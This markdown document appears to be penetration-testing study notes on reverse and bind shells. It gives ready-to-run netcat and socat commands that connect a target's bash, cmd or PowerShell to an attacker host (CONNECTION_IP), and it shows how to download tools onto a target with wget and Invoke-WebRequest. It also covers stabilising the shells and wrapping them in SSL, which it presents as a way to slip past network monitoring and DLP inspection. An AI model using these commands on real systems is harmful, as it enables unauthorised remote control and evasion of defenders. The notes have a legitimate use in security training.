# Shells

- Reverse shells and bind shells differ in the direction of connection to the Attacker host, as shown in the image below.

![alt text](shellconnectiongraphic.png)

Reverse shells work best when:

- The target can make outbound connections (most common scenario)
- Firewalls block inbound connections to the target
- The target is behind NAT (Network Address Translation) without port forwarding
- You want to control the listening port on your own machine

Bind shells work best when:

- Outbound connections from the target are heavily restricted
- You cannot accept inbound connections on your machine
- The target has accessible ports (through firewall rules or port forwarding)
- You need multiple people to access the same shell

## Tools for Creating Shells

- Netcat provides the foundation for quick, universal shell connectivity that works everywhere. Use it to prove that shell access is possible and for rapid initial access scenarios.
- Rlwrap improves the netcat experience by adding essential usability features. Wrap your netcat listeners with rlwrap whenever you expect to use the shell for more than basic command execution.
- Socat delivers professional-grade shell stability and security. Upgrade to socat when you need reliable long-term access, interactive program support, or encrypted communications.
- Msfvenom and multi/handler provide enterprise capabilities for complex scenarios. Choose this combination when you need cross-platform payloads, advanced evasion, or post-exploitation frameworks.

## Using Netcat

Run netcat in listen mode on your attacking machine to catch a reverse shell. The key options are:

l: Listen for an inbound connection (server mode)
v: Verbose output (display connection information)
n: Skip DNS lookups (numeric IPs only)
p: Specify the port to listen on

### Creating a Reverse Shell

Choosing a port above 1024 (such as 4444 or 8080) avoids the need for root privileges. Ports 80, 443 or 53 may be permitted through firewalls, but sudo is required to bind them.

eg; `sudo nc -lvnp 4444`

To establish a reverse shell on the target of evaluation, run:

`nc CONNECTION_IP 4444 -e /bin/bash`

### Creating a Bind Shell

On the target, run `nc -lvnp 8080 -e /bin/bash`

On the attacker machine, run `nc MACHINE_IP 8080`

## Using Socat

Socat uses a syntax different from netcat's, but the concept remains the same. Instead of simple flags, socat uses "address specifications" that describe endpoints and their properties. The basic format is socat [options] address1 address2, where data flows between the two addresses.

### Creating a Reverse Shell

On attacker: `socat TCP-L:443 -`

On target: `socat TCP:CONNECTION_IP:443 EXEC:"bash -li"`

For Windows targets: `socat TCP:CONNECTION_IP:443 EXEC:powershell.exe,pipes`

Connect back using `TCP:host:port` to specify the destination and `EXEC:` to execute a program when the connection is established. The `bash -li` creates a login interactive shell that provides a more complete environment than a basic shell.

Socat works equally well on Windows systems. Replace bash with Windows shell executables and add the pipes option to handle Windows named pipes for input/output redirection properly.

### Creating a Bind Shell

On Linux targets: `socat TCP-L:8088 EXEC:"bash -li"`

On Windows targets: `socat TCP-L:8088 EXEC:cmd.exe,pipes`

On the attacker machine: `socat TCP:MACHINE_IP:8088 -`

## Stabilising a shell

### Spawning a TTY with Python

Many Linux systems have Python installed by default. The pty (pseudo-terminal) module can create an interactive shell resembling a real terminal session. A TTY provides proper input/output handling and enables features like job control.

Attacker Machine:

- Retrieve terminal dimensions by using the command `stty size`.
- Start a listener with `nc -lvnp 4444`.

Target Machine:

- Trigger the reverse shell using `nc CONNECTION_IP 4444 -e /bin/bash`.

Attacker Machine:

- Within the netcat shell, run `python3 -c 'import pty; pty.spawn("/bin/bash")'`.
- Next, set the terminal type environment variable so that programs can format their output correctly using `export TERM=xterm`.
- To complete stabilisation, suspend the shell using `CTRL + Z` and run `stty raw -echo` within the attacker terminal.
- Resume the target terminal using `fg`, and use `stty rows ROWS cols COULMNS`, corresponding to the numbers from the terminal dimensions.

### Stabilising a shell with rlwrap

Start the listener with `rlwrap nc -lvnp 4444` on the attacker machine.

Follow the steps as above with python.

### Stabilising a Shell with Socat

For the best experience, stabilise the shell with Socat. Begin by serving the Socat binary from your attacker machine, for instance via `sudo python3 -m http.server 80`.

To transfer the file to a Linux target, use `wget http://CONNECTION_IP/socat -O /tmp/socat` followed by `chmod +x /tmp/socat`.

To transfer to a Windows target, use PowerShell's `Invoke-WebRequest` cmdlet via `-Uri http://CONNECTION_IP/socat.exe -OutFile C:\Windows\Temp\socat.exe`.

To establish the shell, do the following:

From the Attacker:

```bash
socat TCP-L:5555 FILE:`tty`,raw,echo=0
```

On the target:

```bash
/tmp/socat TCP:CONNECTION_IP:5555 \
EXEC:"bash -li",pty,stderr,sigint,setsid,sane
```

## Encrypting Shell Traffic

Encryption serves multiple purposes in post-exploitation scenarios. Network defenders often monitor for suspicious plaintext protocols on unusual ports. A netcat connection to port 4444 raises immediate red flags. However, SSL traffic on ports 443 (HTTPS) or 8443 appears normal and blends in with legitimate web traffic.

Additionally, many organisations deploy DLP solutions that inspect network traffic for sensitive data or suspicious commands. Encrypted shells prevent content inspection, bypassing these security controls. Finally, some compliance frameworks require encryption of administrative connections, making encrypted shells necessary for specific environments.

SSL/TLS encryption requires certificates to establish secure connections. For shell purposes, you can create self-signed certificates that provide encryption without a certificate authority. The target system will accept these certificates when verification is disabled.

Generate a certificate and private key using OpenSSL. The req command creates a certificate signing request, --newkey rsa:2048 generates a 2048-bit RSA key pair, -nodes creates an unencrypted private key (no passphrase), and -x509 outputs a self-signed certificate instead of a request:

```bash
openssl req -newkey rsa:2048 -nodes \
-keyout shell.key -x509 -days 365 -out shell.crt
```

Combine the certificate and private key into a single PEM file that socat can use.

```bash
cat shell.key shell.crt > shell.pem
ls -la shell.*
```

### Encrypted Reverse Shells

On the attacker machine, spawn an encrypted listener using `socat OPENSSL-LISTEN:443,cert=shell.pem,verify=0 -`

On Linux Targets, connect back using `socat OPENSSL:CONNECTION_IP:443,verify=0 EXEC:/bin/bash`

On Windows Targets, connect back using `socat OPENSSL:CONNECTION_IP:443,verify=0 EXEC:powershell.exe,pipes`

### Encrypting Bind Shells

- Create a Listener and serve Socat and the certificate from your attacker machine.

#### Linux Bind Shells

On the target, run `wget http://CONNECTION_IP/shell.pem -O /tmp/shell.pem` to get the certificate.
On the target, start the encrypted listener using `socat OPENSSL-LISTEN:8443,cert=/tmp/shell.pem,verify=0 EXEC:"bash -li"`.

To connect back from the attacker, run `socat OPENSSL:MACHINE_IP:8443,verify=0 -`.

#### Windows Bind Shells

On the target, run the following comments to get the certificate and start the shell.

```bash
Invoke-WebRequest -Uri http://CONNECTION_IP/shell.pem -OutFile C:\Windows\Temp\shell.pem
socat OPENSSL-LISTEN:8443,cert=C:\Windows\Temp\shell.pem,verify=0 EXEC:cmd.exe,pipes
```

### Encrypted TTY Shells

Combine SSL encryption with full TTY functionality for the most secure and usable shell experience.

Run the following to use the following command on the attacker machine to start the encrypted listener.

```bash
socat OPENSSL-LISTEN:443,cert=shell.pem,verify=0 FILE:`tty`,raw,echo=0
```

On the target, connect using:

```bash
socat OPENSSL:CONNECTION_IP:443,verify=0 \
EXEC:"bash -li",pty,stderr,sigint,setsid,sane
```

## Operational Considerations

Port selection matters in real engagements. Port 443 (HTTPS) is the safest bet since it's expected to carry SSL traffic. Ports 8443 or 9443 also look normal for web services. Anything unusual will attract attention.
